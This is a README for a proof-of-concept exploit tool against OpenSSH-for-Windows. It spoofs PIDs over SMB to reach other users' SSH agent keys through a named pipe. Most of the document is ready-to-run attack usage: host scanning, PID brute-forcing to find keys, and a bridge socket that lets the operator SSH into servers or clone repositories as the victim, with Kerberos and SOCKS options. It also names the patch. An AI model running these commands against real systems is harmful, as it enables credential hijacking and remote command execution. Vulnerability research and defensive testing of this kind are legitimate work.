# OpenSSH-for-Windows PID Spoofing to RCE

On affected OpenSSH-for-Windows builds, the `\\.\pipe\openssh-ssh-agent` named pipe uses `GetNamedPipeClientProcessId` to identify the user whose agent keys should be accessible.

A remote user who can authenticate to SMB and open the named pipe can supply a spoofed PID in SMB2 requests. If that PID belongs to another user with accessible agent keys, the attacker can request SSH authentication signatures from that user's agent. This can lead to command execution on an SSH server that accepts the key, without exporting the private key.

**Recommendation:** 
An unrelated patch for CVE-2025-27731 addresses this issue by introducing `PIPE_REJECT_REMOTE_CLIENTS` available in OpenSSH-for-Windows `9.8.2.0p2-Preview`, released April 8, 2025.

# Usage

The tool has two modes:

- `analyze` authenticates to SMB and opens the agent named pipe using PID 4. Add `--find-ssh-keys` to scan for accessible agent identities.
- `exploit` opens the PIDs supplied with `--pids` and exposes their combined identities through one local Unix socket.

Credentials are positional and must appear before the flags. Quote the entire `DOMAIN\user:password` value.

## Analyze

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST
```

Check multiple hosts:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --hosts hosts.txt
```

The default check opens the pipe once with PID 4 and prints a review line and result for each host:

```text
# Reviewing WIN01.EXAMPLE.TEST as EXAMPLE\user for openssh-ssh-agent named pipe
[+] Vulnerable

# Reviewing WIN02.EXAMPLE.TEST as EXAMPLE\user for openssh-ssh-agent named pipe
[-] Not Vulnerable

# Reviewing WIN03.EXAMPLE.TEST as EXAMPLE\user for openssh-ssh-agent named pipe
[-] WIN03.EXAMPLE.TEST: Timed out while opening the OpenSSH agent named pipe. The per-target timeout was 3m.
```

`Vulnerable` means the agent pipe accepted a remote SMB open. `Not Vulnerable` means SMB explicitly reported the pipe missing or denied the pipe open. DNS, authentication, connection, timeout, busy-pipe, and unexpected failures explain which operation failed and include the reported error. Add `--debug` for the full sequence of steps. A later key-scan failure prints the error and any keys already found. The quick check does not establish that another user's keys are available.

Add `--find-ssh-keys` to search `4-10000` in steps of four, reusing the same authenticated SMB session:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --find-ssh-keys
```

Select different PIDs with `--pids`, which requires `--find-ssh-keys` in analyze mode. It accepts individual IDs, inclusive ranges, or a mixture, such as `9050,10250,1000-1100`. Explicit ranges include every integer. IDs must be between 1 and 4294967295; duplicates are removed and at most 1000000 distinct IDs may be selected per invocation.

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --find-ssh-keys \
  --pids 9050,10250,1000-1100 \
  --debug \
  --timeout 30m
```

The scan range and newly discovered public keys are always shown. `--debug` also announces each batch and reports PIDs exposing already identified keys. The final report lists every distinct public key once, with all accessible PIDs, its fingerprint, and its comments. PID lists wrap after every ten entries. One ready-to-run exploit command selects PIDs that cover all discovered keys. If a comment contains a complete `username@host`, an additional command includes `--auto` for that destination. `--json` also retains every observed PID for each key. Keys with the same comment remain separate when their public keys differ.

One PID can expose several keys with different comments, and several PIDs can expose the same keys. Comments are unverified labels: they do not identify the Windows process owner or prove that a destination accepts a key. JSON output includes the findings without credential-bearing shell commands.

A completed scan with no findings prints:

```text
[*] No SSH agent keys were found in the scanned PID range. The agent may have no keys loaded. Specify `--pids` to scan a different range.
```

## Exploitation

Use the command printed by `analyze --find-ssh-keys`. It selects PIDs that cover all discovered keys:

```sh
./ssh-poc exploit 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --pids 2500,4200
```

The bridge stays in the foreground and prints the available keys and its socket path. Run socket commands in another terminal and replace the angle-bracket placeholders:

```sh
export SSH_AUTH_SOCK=/tmp/ssh-poc-EXAMPLE/agent-combined.sock
ssh 'EXAMPLE\admin@<target-system>'

export SSH_AUTH_SOCK=/tmp/ssh-poc-EXAMPLE/agent-combined.sock
git clone 'git@<git-host>:<owner>/<repository>.git'
```

Use the exact path printed by the tool. The combined agent opens the requested PIDs, reuses one authenticated SMB session, and lists each distinct key once. Signing requests go to a PID that exposed the requested public key; another supplied PID is tried if it also exposed the key and the first access path fails. The combined key list is a snapshot taken when the bridge starts. Restart the bridge to discover newly added keys. Socket mode shows the host summary and full public-key list. Choose the SSH username accepted by the destination. `--debug` adds connection details. Stop the bridge with Ctrl-C to remove its socket.

To offer one specific key, save its printed `Public key:` value to a file, then use the same exported socket:

```sh
ssh -o IdentitiesOnly=yes -i '<public-key-file>' '<ssh-user>@<target-system>'
```

To start an interactive SSH session directly, add `--auto USER@HOST`:

```sh
./ssh-poc exploit 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --pids 2500 \
  --auto 'EXAMPLE\admin@sshserver.example.test'
```

This uses the SSH client embedded in the binary; no local `ssh` executable is required. It accepts any SSH host key automatically. It does not read or update `~/.ssh/known_hosts`. The SSH connection uses the tool's `--socks` and `--ns` settings. Use `USER@HOST:PORT` for a non-default SSH port. The bridge and its socket close when the SSH session exits. OpenSSH client configuration files are not read by the embedded client.

`--pids` accepts one PID, a comma-separated list, or inclusive ranges, such as `2500,4200-4204`. Exploit mode opens only those selected PIDs. `--pid` and `--scan-pids` are not supported. `--socket PATH` chooses a specific socket path; an existing file or socket is never overwritten.

# Additional Options

- `--socket PATH` chooses the Unix socket used by exploit mode.
- `--auto USER@HOST` opens the embedded SSH client through the agent bridge.
- `--timeout 3m` sets the timeout per target or bridge startup. A running bridge has no time limit.
- `--json` produces one JSON result per analyzed host, including `outcome` (`vulnerable`, `not_vulnerable`, or `error`), the failure stage, and any error message. A deadline failure also includes `timeout_stage`, identifying the operation that was in progress.
- `--debug` shows detailed analysis steps, errors, and live scan progress.
- `NO_COLOR=1` disables colored output.
- `--help` shows all available options.

## Kerberos

NTLM is the default. Add `--auth kerberos` and `--kdc` to use Kerberos.

With a password:

```sh
./ssh-poc analyze 'EXAMPLE.TEST\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --auth kerberos \
  --kdc 192.0.2.10
```

With an existing TGT:

```sh
KRB5CCNAME=FILE:user.ccache ./ssh-poc analyze 'EXAMPLE.TEST\user' \
  --host WIN01.EXAMPLE.TEST \
  --auth kerberos \
  --kdc 192.0.2.10
```

- Kerberos requires a hostname for `--host`. Use the machine's DNS FQDN; IP targets are rejected.
- In a hosts file, an invalid IP entry fails individually and processing continues.
- `--kdc` is required. The tool obtains a TGT when a password is supplied, then requests a `cifs/HOSTNAME` service ticket before authenticating to SMB.
- Omit `:password` to use `KRB5CCNAME`. Only `FILE:` caches and bare cache-file paths are supported.
- The cached username must match the supplied username. The domain may be the full realm or its first label.
- DNS defaults to the specified KDC on port `53`. Override it with `--ns SERVER` or `--ns SERVER:PORT`.
- Use an IP address for `--kdc` or `--ns` if the system cannot resolve the domain controller.

## SOCKS

Both modes accept `--socks`:

```sh
./ssh-poc analyze 'EXAMPLE\user:password' \
  --host WIN01.EXAMPLE.TEST \
  --socks socks5h://127.0.0.1:1080
```

- `socks5://` resolves destination names in the tool.
- `socks5h://` passes destination hostnames to the proxy for resolution.
- SMB, Kerberos, DNS, and the embedded `--auto` SSH connection use the proxy. Kerberos and DNS use TCP. Configure any proxy needed by a separate SSH client in that client.
- `--ns` controls DNS lookups performed by the tool. With `socks5h`, ordinary destination names are resolved by the proxy.
- The proxy's own hostname uses the system resolver.
- Proxy authentication is supported: `socks5h://user:password@proxy:1080`. URL-encode reserved characters in the username or password.
- Proxy failures do not fall back to direct connections.
- Exploit commands printed by `analyze` preserve `--socks`.

# Building on Linux

Install Go 1.24 or newer, then run these commands from the repository root:

```sh
go version
cd src
go test -mod=vendor ./...
go vet -mod=vendor ./...
CGO_ENABLED=0 go build -mod=vendor -trimpath -o ../ssh-poc .
cd ..
./ssh-poc --help
```

This builds a standalone executable for your current Linux architecture. The build and release workflows also produce `ssh-poc-linux-amd64`, `ssh-poc-linux-386`, `ssh-poc-linux-arm64`, and `ssh-poc-linux-armv7`. To cross-compile one of those binaries on Linux:

```sh
cd src
CGO_ENABLED=0 GOOS=linux GOARCH=arm64 go build -mod=vendor -trimpath -o ../ssh-poc-linux-arm64 .
```

Use `GOARCH=amd64` for x86-64, `GOARCH=386` for 32-bit x86, or `GOARCH=arm GOARM=7` for ARMv7.

Keep the supplied `vendor` directory. It contains the Manticore changes required by the PoC; running `go mod vendor` would overwrite them.

Optionally, install the binary in your path:

```sh
sudo install -m 0755 ssh-poc /usr/local/bin/ssh-poc
ssh-poc --help
```

# Credit

- [The Manticore Project](https://github.com/TheManticoreProject/Manticore) — SMB, NTLM, and native Kerberos support. This project uses Manticore v1.1.6 with vendored PID and transport changes.
- [OpenAI Codex](https://openai.com/codex/) — implementation, CLI refinement, tests, documentation, and live lab validation, guided by the repository author's research and requirements.
- The Go project — [`x/crypto/ssh`](https://pkg.go.dev/golang.org/x/crypto/ssh), [`x/net/proxy`](https://pkg.go.dev/golang.org/x/net/proxy), and [`x/term`](https://pkg.go.dev/golang.org/x/term).
